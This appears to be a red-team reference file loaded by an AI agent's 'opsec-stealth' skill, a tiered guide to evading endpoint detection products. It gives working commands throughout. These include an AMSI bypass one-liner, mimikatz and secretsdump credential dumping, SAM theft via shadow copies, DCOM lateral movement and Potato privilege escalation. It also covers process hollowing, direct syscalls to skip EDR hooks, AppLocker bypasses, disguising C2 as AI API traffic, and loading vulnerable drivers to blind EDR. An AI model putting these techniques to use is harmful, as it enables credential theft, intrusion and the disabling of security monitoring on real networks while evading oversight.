# EDR BYPASS MATRIX — opsec-stealth reference
Read on demand when opsec-stealth/SKILL.md routes here for EDR-tier-specific guidance.

---
## EDR FINGERPRINTING (DETAILED)

### CrowdStrike Falcon
  Process: CSFalconService.exe, csagent.exe, CSFalconContainer.exe
  Registry: HKLM\SYSTEM\CurrentControlSet\Services\csagent
            HKLM\SOFTWARE\CrowdStrike\{FB6F12C7-...}
  Network:  *.cloudsink.net, *.crowdstrike.com (beacon)
  Kernel:   csagent.sys (kernel driver — PPL process)

### SentinelOne
  Process: SentinelAgent.exe, SentinelServiceHost.exe
  Registry: HKLM\SYSTEM\CurrentControlSet\Services\SentinelAgent
  Network:  *.sentinelone.net
  Kernel:   sentinelmonitor.sys

### Carbon Black (VMware CB Cloud / CB Response)
  Process: cb.exe, RepMgr.exe, cbsensor
  Registry: HKLM\SOFTWARE\Carbon Black
  Network:  *.carbonblack.com, *.confer.net
  File:     /opt/carbonblack/cbagentd (Linux)

### Microsoft Defender for Endpoint (MDE)
  Process: MsSense.exe, SenseIR.exe, SenseCnfgr.exe
  Registry: HKLM\SYSTEM\CurrentControlSet\Services\Sense
  Network:  *.microsoft.com (WD telemetry)

### Cylance
  Process: CylanceSvc.exe
  Registry: HKLM\SOFTWARE\Cylance\Desktop

---
## TIER 0 — NO EDR / DEFENDER ONLY

  Techniques allowed:
  - Direct LSASS read (mimikatz privilege::debug + sekurlsa::logonpasswords)
  - pypykatz against procdump output
  - Standard metasploit payloads (if AMSI bypassed)
  
  AMSI bypass first (PowerShell):
    [Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)

---
## TIER 1 — SENTINELONE / CROWDSTRIKE

  Avoid:
    - Direct mimikatz (detected by kernel hook on NtReadVirtualMemory → lsass)
    - Suspicious parent-child process chains (cmd spawning powershell spawning net.exe)
    - Script-based payloads without obfuscation

  Use instead:
    A) Remote secretsdump (no binary on target):
       secretsdump.py {{DOMAIN}}/{{USER}}:{{PASS}}@{{TARGET_IP}}
    
    B) VSS shadow copy (bypasses live LSASS protection):
       vssadmin create shadow /for=C:
       copy "\\?\GLOBALROOT\Device\HarddiskVolumeShadowCopyN\Windows\System32\config\SAM" C:\Temp\
       copy "\\?\GLOBALROOT\Device\HarddiskVolumeShadowCopyN\Windows\System32\config\SYSTEM" C:\Temp\
       secretsdump.py -sam SAM -system SYSTEM LOCAL
    
    C) DCOM lateral movement (lowest noise):
       dcomexec.py {{DOMAIN}}/{{USER}}:{{PASS}}@{{TARGET_IP}} 'whoami'
       # Uses ShellWindows/ShellBrowserWindow — no service install, no new service

  Process injection target: svchost.exe, explorer.exe (avoid lsass, csrss)

---
## TIER 2 — CARBON BLACK / CYBEREASON

  Avoid:
    - Any new binary execution (CB watches ALL new process creations)
    - PowerShell execution (heavy monitoring)
    - Scheduled task creation

  Use instead:
    A) Fileless WMI (no binary, in-memory only):
       Invoke-WmiMethod -ComputerName {{TARGET}} -Class Win32_Process -Name Create \
         -ArgumentList "cmd /c whoami > C:\Temp\out.txt"
    
    B) LOLBins only:
       certutil, bitsadmin, mshta, rundll32 (for file transfer/execution)
    
    C) Registry-based staging:
       reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v svc /d "payload"
       (Avoids file drop — note: persistence only if in scope)
    
    D) Remote impacket execution (preferred — no local binary):
       All impacket tools run from attacker host against target over network

---
## PROCESS HOLLOWING (ADVANCED — STEALTH EXECUTION)

  Concept: Replace legitimate process memory with payload → execution in trusted context
  
  Workflow:
  1. Spawn target process in SUSPENDED state: CreateProcess with CREATE_SUSPENDED
  2. Unmap legitimate image: ZwUnmapViewOfSection
  3. Write payload: VirtualAllocEx + WriteProcessMemory
  4. Redirect execution: SetThreadContext (EIP/RIP to payload OEP)
  5. Resume: ResumeThread
  
  Event IDs generated: Sysmon 8 (CreateRemoteThread), 10 (ProcessAccess)
  Suitable target processes: svchost.exe, explorer.exe, RuntimeBroker.exe

---
## TOKEN IMPERSONATION — POTATO FAMILY

  Scenario: Service account has SeImpersonatePrivilege (IIS, SQL, Exchange)
  
  PrintSpoofer (Windows 10+, Server 2016+):
    PrintSpoofer.exe -i -c cmd.exe
  
  GodPotato (most universal — Windows 8–2022):
    GodPotato.exe -cmd "whoami"
  
  SweetPotato (DCOM-based):
    SweetPotato.exe -a "cmd /c whoami"
  
  JuicyPotatoNG (Server 2019+):
    JuicyPotatoNG.exe -t * -p cmd.exe -a "/c whoami"

  Detection evasion: GodPotato most recommended (no leaked CLSID dependency)
  Event IDs: 4624 (type 3 logon), 4648 (explicit credentials)

---
## DCOM LATERAL MOVEMENT (STEALTHIEST REMOTE EXEC)

  # ShellWindows object (port 135 DCOM):
  dcomexec.py {{DOMAIN}}/{{USER}}:{{PASS}}@{{TARGET}} 'cmd /c whoami > C:\Temp\o.txt' \
    -object ShellWindows
  
  # MMC20.Application (alternate DCOM object):
  dcomexec.py {{DOMAIN}}/{{USER}}:{{PASS}}@{{TARGET}} 'cmd /c whoami' \
    -object MMC20

  Why DCOM is stealthy:
  - No new service installation (unlike psexec)
  - No SMB pipe creation (unlike smbexec)
  - Uses DCOM/RPC (135/dynamic) — looks like normal Windows RPC traffic
  - No 7045 (Service Installed) event generated
  
  Events generated: 4624 (Type 3 logon), DCOM activation (no standard alert rule)

---
## KEY EVENT IDs REFERENCE

| Event ID | Description                           | Stealth concern |
|----------|---------------------------------------|-----------------|
| 4624     | Logon success                         | Always generated|
| 4625     | Logon failure                         | Spray detection |
| 4648     | Logon with explicit credentials       | PTH / runas     |
| 4688     | Process creation                      | High — EDR hook |
| 4698     | Scheduled task created                | HIGH             |
| 4720     | User account created                  | Persistence      |
| 4728/4732| Group member added                    | Privilege change |
| 7045     | Service installed                     | psexec detection|
| 4661/4662| Object accessed (AD DS)               | ACL abuse        |
| 4663     | Object access attempt                 | File access      |
| Sysmon 1 | Process create (detailed)             | EDR + Sysmon     |
| Sysmon 3 | Network connection                    | C2 beaconing     |
| Sysmon 7 | Image loaded (DLL)                    | DLL injection    |
| Sysmon 8 | CreateRemoteThread                    | Injection        |
| Sysmon 10| ProcessAccess (OpenProcess lsass)     | LSASS dump       |

---
## DIRECT SYSCALLS — BYPASS EDR USER-LAND HOOKS

  PROBLEM: EDR (CrowdStrike, SentinelOne, CB) hooks NTAPI functions in ntdll.dll:
    NtAllocateVirtualMemory, NtWriteVirtualMemory, NtCreateThreadEx, NtOpenProcess
  → Every call to these functions passes through EDR's JMP instruction first

  SOLUTION: Bypass user-land entirely — call kernel directly with hardcoded syscall number
    mov r10, rcx          ; syscall stub setup
    mov eax, 0x18         ; syscall number for NtAllocateVirtualMemory (varies by OS)
    syscall               ; jump directly to kernel — EDR hook never executes

  TOOLS IMPLEMENTING DIRECT SYSCALLS:
  - SysWhispers3 — generates ASM stubs dynamically (resolves SSN at runtime)
  - HellsGate    — reads syscall number from disk copy of ntdll.dll
  - TartarusGate — reads from mapped ntdll.dll in process memory
  - HalosGate    — adjacent-stub technique (even if function is hooked)
  - FreshyCalls   — PEB walk to find clean ntdll.dll image

  WHEN TO USE:
  - EDR Tier 1/2 present (CrowdStrike, SentinelOne)
  - Standard injection attempts generate alerts
  - AMSI bypass alone is insufficient (kernel callbacks still fire)

---
## APPLOCKER BYPASS MATRIX

| Bypass Method          | Binary Used           | Requires Net? | Notes                          |
|------------------------|-----------------------|---------------|--------------------------------|
| WMIC XSL               | WMIC.exe              | Yes (UNC)     | Most reliable, LOLBIN          |
| Regsvr32 (squiblydoo)  | regsvr32.exe          | Yes (HTTP)    | Executes arbitrary COM server  |
| Mshta.exe              | mshta.exe             | Yes/No        | VBScript/JScript execution     |
| InstallUtil            | installutil.exe       | No            | .NET assembly, no execute rule |
| Regasm / Regsvcs       | regasm.exe            | No            | Unmanaged .NET COM             |
| MSBuild                | MSBuild.exe           | No            | Inline task execution (.xml)   |
| Csc.exe + rundll32     | csc.exe + rundll32    | No            | Compile + exec in-place        |
| COM object technique   | PowerShell (indirect) | No            | XSL + Msxml2.DOMDocument.6.0   |

  # MSBuild inline task (no network required):
  # Create .csproj or .xml with UsingTask + Exec element
  # MSBuild.exe payload.csproj  → executes arbitrary C# in-process

---
## TRAFFIC BLENDING DETECTION BYPASS

  PROBLEM: NDR (Network Detection & Response) tools detect:
    1. Periodic beaconing (fixed interval → statistical detection)
    2. Unusual destination IPs (new IP not in baseline)
    3. DGA (Domain Generation Algorithm) — high entropy domains
    4. Payload size anomalies (large upload vs download ratio)

  SOLUTIONS (from MIT/Vectra AI research):
    1. DOMAIN FRONTING via Cloudflare CDN:
       - SNI = legit Cloudflare domain (appears as traffic to cloudflare.com)
       - Host header = actual C2 backend server
       - NDR sees TLS to Cloudflare (trusted), not your C2

    2. EVENT-DRIVEN BEACONING (eliminates timing IoC):
       - Agent dormant until triggered by server push (webhook/long-poll)
       - No periodic connection → no statistical heartbeat signature
       - Mimics legitimate push notification behavior (same as Slack, Teams, etc.)

    3. STREAM/NON-STREAM MIXING (breaks packet-size fingerprinting):
       - Alternate chunked streaming responses with normal responses
       - Breaks constant-size packet fingerprinting used by some NDR tools

    4. CHAFF GENERATION (dilutes signal):
       - Send 5-10 benign legitimate-looking API requests per 1 operational request
       - NDR threshold-based rules require sustained anomalous traffic to alert

  AI TRAFFIC IMPERSONATION (advanced — from MIT/Vectra paper):
    - C2 structured as MCP-over-HTTPS (Model Context Protocol)
    - Traffic pattern IDENTICAL to api.anthropic.com calls
    - JSON-RPC 2.0 format over SSE (Server-Sent Events) — standard AI API pattern
    - Blends with legitimate AI tool usage (Copilot, Claude, etc.)
    - Zero EDR alerts in CrowdStrike + SentinelOne lab (demonstrated empirically)

---
## BYOVD (BRING YOUR OWN VULNERABLE DRIVER)

  CONCEPT: Load a legitimate but vulnerable kernel driver → exploit to kill EDR
  - EDR kernel driver operates at ring-0
  - If you can write kernel memory, you can null out EDR driver's callbacks
  - BYOVD avoids needing a kernel vulnerability — use SIGNED vulnerable driver instead

  KNOWN VULNERABLE DRIVERS:
  | Driver           | Product              | Exploit                          |
  |------------------|----------------------|----------------------------------|
  | RTCore64.sys     | MSI Afterburner      | Arbitrary kernel R/W via IOCTL   |
  | DBUtil_2_3.sys   | Dell BIOS Utility    | Local privesc + kernel R/W       |
  | gdrv.sys         | GIGABYTE             | Ring-0 kernel R/W                |
  | AsrDrv104.sys    | ASRock               | Arbitrary kernel R/W             |
  | mhyprot2.sys     | Genshin Impact anti-cheat | EoP (ironic, abused in-wild)|

  WORKFLOW:
  1. Load driver (requires admin): sc create vuln binPath="C:\driver.sys" type=kernel
  2. Open device handle: CreateFile("\\\\.\\DriverName", ...)
  3. Send IOCTL to read/write kernel address of EDR callbacks (ObRegisterCallbacks)
  4. NULL out EDR callback pointer → EDR blind to process events
  5. (Optional) Unload driver after: sc delete vuln

  DETECTION: Windows Driver Verifier (if enabled), kernel integrity checks
  MITRE: T1014 (Rootkit), T1562.001 (Disable Security Tools)
